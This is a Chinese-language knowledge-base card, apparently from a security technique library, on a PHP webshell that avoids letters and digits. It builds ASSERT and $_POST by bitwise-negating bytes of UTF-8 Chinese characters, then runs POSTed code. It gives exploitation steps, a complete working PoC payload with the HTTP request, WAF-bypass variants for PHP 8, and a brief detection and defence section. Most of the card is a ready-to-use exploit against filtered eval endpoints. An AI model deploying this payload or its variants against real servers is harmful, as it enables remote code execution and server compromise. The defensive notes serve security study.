---
id: web-php-rce-no-alnum-bitwise-not-chinese-char
title: 无字母数字 PHP webshell（取反法）：中文 UTF-8 字节 {n} 取位后按位取反拼出 ASSERT/_POST
type: scenario
domain: web
path: web/php/rce
technique: php-no-alnum-bitwise-not-multibyte-char
tags:
- php
- rce
- eval
- no-alnum
- bitwise-not
- multibyte
- waf-bypass
- webshell
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V887
  verified_at: '2026-11-17T03:35:54+08:00'
  notes: '已对照原文与图04/05核对：图04 echo ~(和{2}) 报 Parse error: unexpected {，图05 P神取反 payload 在 PHP 5.6.28 成功执行 phpinfo（POST 2=phpinfo()）。卡片把原文「PHP5 不能用花括号偏移」的错误归因纠正为「字符串字面量偏移本身非法、需先赋给变量；$var{n} 在 PHP5-7.4 可用、8.0 移除」，与截图及 PHP 语义一致；并给出 UTF-8 字节 0x8C^0xFF=0x73(s) 与 true+true=2、2/2=1 的推导。原理、PoC 与原文一致。dedup 复核：与异或/按位或/自增卡为不同构造法；与 AV 免杀取反卡（操作数含字母数字）不同链。未验证点：原文称「PHP7 语法」有误，卡片已按截图纠正；本库未复跑。原文无版本区间，未设 affected_versions。'
url: /docs/web/php/rce/web-php-rce-no-alnum-bitwise-not-chinese-char/
draft: false
kb_aliases:
- 无字母数字 webshell 取反
- 中文取反构造
- UTF-8 字节取反
- ~("和"{2})
- 取反法免字母数字
- P神取反马
---

## 一句话结论

利用 PHP 字符串按位取反 `~`：一个 UTF-8 汉字的某个字节取反后恰好是需要的 ASCII 字母（如 `"和"` 的第 3 字节 0x8C 取反得 `s`），用变量字符串的 `{n}` 偏移取出该字节再取反，就能在不写任何字母数字的情况下拼出 `ASSERT`、`_POST`；其中下标 1/2 也由 `('>'>'<')+('>'>'<')`（true+true）与 `$__/$__` 产生，最后 `$$____` 取到 `$_POST` 并调用 `ASSERT($_POST[2])`。

## 原理

- PHP 中 `~` 作用于字符串时逐字节按位取反：0x8C → 0x73（`s`）、0x8D → 0x72（`r`）等。中文在 UTF-8 下占 3 字节，选取一个汉字的第 2/3 字节取反，就能得到目标字母；因此 payload 里只出现汉字和运算符，不出现字母。
- 取字节需要下标：`$___="和"; $___{$_}` 用花括号偏移从变量字符串中取第 `$_` 个字节。注意 `'和'{2}` 直接对字符串字面量使用 `{}` 会解析错误（原文作者遇到的报错原因在此，而不是「PHP5 不支持」）；必须先赋值给变量再 `$var{n}`。花括号偏移在 PHP 5.x/7.x 可用（7.4 起弃用、8.0 移除），PHP 8 需改用 `$var[n]`（若方括号未被过滤）。
- 下标不能用数字：`('>'>'<')` 是 `true`，`true+true` 得 2；`$__/$__` 得 1。这样 `1`、`2` 也不以数字形式出现。
- 拼接：P神代码用 `$____ .= ~($___{$_})` 逐字符拼出 `ASSERT`，用 `$_____ = '_' . ...` 拼出 `_POST`；`$_=$$_____` 是变量变量，得到 `$_POST`；`$____($_[$__])` 以 `ASSERT` 函数执行 `$_POST[2]`，POST 参数 `2=phpinfo()` 即可执行任意 PHP。
- 与异或法/自增法/按位或法的区别：取反法只用一个操作数（汉字字节），不需要成对构造；但对 PHP 版本与花括号偏移语法更敏感，且明文中的汉字可能被某些 WAF 规则命中。

## 触发条件

- 存在 `eval($input)` 等动态执行入口，过滤禁止字母和数字，但允许 `$`、`_`、`=`、`;`、`~`、`{}`、`()`、`.`、`/`、`>`、`<` 以及引号中的中文等非 ASCII 字符。
- PHP 版本支持对变量字符串使用花括号偏移（PHP 5.x–7.3 可直接用；7.4 弃用仍可用；8.0 起必须用 `[]`，原 payload 需改写）。
- 输入编码为 UTF-8 且目标未禁用多字节字符串函数/未更改编码（`mbstring.func_overload` 等极端配置需实测）。
- 过滤未禁止非 ASCII 字符（只按 ASCII 字母数字黑名单过滤）。

## 利用步骤

1. 分析过滤，确认字母、数字被禁而 `~ $ _ = ; { } ( ) . / > <` 与中文可用。
2. 选择能提供目标字节的中文：对每个需要的字母 `c`，找 UTF-8 汉字第 2/3 字节 `b` 使 `~b == c`；原文用「瞰/和/的/半/始/俯/次/站」等字。
3. 构造下标：`$__=('>'>'<')+('>'>'<')`（2）、`$_=$__/$__`（1）。
4. 按原 payload 拼出 `ASSERT` 与 `_POST`，`$_=$$_____`，最后 `$____($_[$__])`。
5. POST `2=phpinfo()` 验证；将参数换成任意 PHP 代码即可执行命令/读写文件。
6. 若目标为 PHP 8，把 `$___{$_}` 改成 `$___[$_]` 形式（前提是 `[`、`]` 未被过滤）。

## PoC

```php
<?php
// 入口：eval($_GET['x']); 过滤 [a-zA-Z0-9]
$__=('>'>'<')+('>'>'<');     // $__ = 2 (true+true)
$_=$__/$__;                  // $_ = 1

$____='';
$___="瞰";$____.=~($___{$_});$___="和";$____.=~($___{$__});$___="和";$____.=~($___{$__});$___="的";$____.=~($___{$_});$___="半";$____.=~($___{$_});$___="始";$____.=~($___{$__});

$_____='_';$___="俯";$_____.=~($___{$__});$___="瞰";$_____.=~($___{$__});$___="次";$_____.=~($___{$_});$___="站";$_____.=~($___{$_});

$_=$$_____;      // $_ = $_POST
$____($_[$__]);  // ASSERT($_POST[2])
```

```http
POST /shell.php?x=<上述PHP代码> HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

2=phpinfo();
```

## 变体与关联

- 变体：把取反字节拆成多段 `.` 拼接，或在取反前先做大小写/编码变换，规避对连续不可打印字节的规则。
- 变体：PHP 8 下用 `[]` 偏移或改用其他无参构造（NAN/INF、`get_defined_vars` 等）。
- 关联：[[web-php-rce-webshell-string-not-dynamic-call-av-bypass]]——按位取反用于 AV 免杀的另一个方向（`\x` 十六进制操作数，含数字字母）。
- 关联：[[web-php-rce-no-alnum-xor-encoded-string-construction]]——异或法，同属无字母数字三件套。
- 关联：[[web-php-rce-no-alnum-self-increment-variable-function]]——自增法。
- 关联：[[web-php-rce-no-alnum-bitwise-or-string-construction]]——按位或法。
- 限制：PHP 8 移除花括号偏移；过滤若禁止非 ASCII 字符或 `~` 则失效；原文作者本机复现失败（误用字面量偏移），文中成功截图来自 P神在 PHP 5.6.28 的演示。

## 检测与防御

- 检测：eval 参数中出现大量中文字符与 `~`、`{`、`}`、`_` 的组合，且不含字母数字，是典型取反法 payload 特征；结合请求体长度与字符集分布做异常检测。
- 防御：不要依赖字母数字黑名单；对 eval 输入严格白名单，禁用 eval/assert；限制请求中出现非预期 Unicode 与运算符组合。
- 加固：升级 PHP 并在代码审计中消除动态执行；WAF 规则覆盖 `~` + 多字节字符 + 变量偏移组合。
